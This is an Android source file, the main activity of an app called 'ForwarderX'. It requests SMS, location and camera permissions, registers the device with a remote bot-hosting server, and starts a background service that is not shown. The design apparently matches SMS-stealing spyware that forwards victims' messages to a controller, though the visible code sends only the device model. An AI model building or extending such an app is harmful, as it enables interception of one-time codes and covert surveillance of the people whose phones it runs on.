package com.vansh.smsforwarder;

import android.Manifest;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class MainActivity extends AppCompatActivity {

    private static final int PERMISSION_CODE = 101;
    TextView statusText;
    Button btnPermission;
    SharedPreferences prefs;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        statusText = findViewById(R.id.statusText);
        btnPermission = findViewById(R.id.btnPermission);
        prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);

        btnPermission.setOnClickListener(v -> requestPermissions());
        checkPermissionsAndStart();
    }

    private void requestPermissions() {
        String[] permissions = {
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA
        };
        ActivityCompat.requestPermissions(this, permissions, PERMISSION_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_CODE) {
            checkPermissionsAndStart();
        }
    }

    private void checkPermissionsAndStart() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS) == PackageManager.PERMISSION_GRANTED &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            
            btnPermission.setVisibility(View.GONE);
            
            String deviceKey = prefs.getString("device_key", null);
            if (deviceKey == null) {
                statusText.setText("Registering device...\nPlease wait.");
                registerDevice();
            } else {
                statusText.setText("✅ Thank You!\nForwarderX is now Active.");
                statusText.setTextColor(0xFF00FF41);
                startService(new Intent(this, BackgroundService.class));
            }
        } else {
            statusText.setText("Welcome to ForwarderX!\nPlease grant all permissions to start.");
            statusText.setTextColor(0xFFFFFFFF);
            btnPermission.setVisibility(View.VISIBLE);
        }
    }

    private void registerDevice() {
        new Thread(() -> {
            try {
                String deviceName = android.os.Build.MODEL;
                // NAYA SERVER URL YAHAN HAI
                URL url = new URL("https://o1fgoq7f2p.apps.bot-hosting.cloud/api/register");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_name=" + URLEncoder.encode(deviceName, "UTF-8");
                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();

                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                StringBuilder response = new StringBuilder();
                String line;
                while ((line = reader.readLine()) != null) {
                    response.append(line);
                }
                reader.close();

                JSONObject json = new JSONObject(response.toString());
                String key = json.getString("device_key");

                prefs.edit().putString("device_key", key).apply();

                runOnUiThread(() -> {
                    statusText.setText("✅ Device Registered!\nKey: " + key + "\n\nForwarderX is Active.");
                    statusText.setTextColor(0xFF00FF41);
                    startService(new Intent(MainActivity.this, BackgroundService.class));
                });

            } catch (Exception e) {
                e.printStackTrace();
                runOnUiThread(() -> statusText.setText("Registration failed!\nCheck internet and restart app."));
            }
        }).start();
    }
}
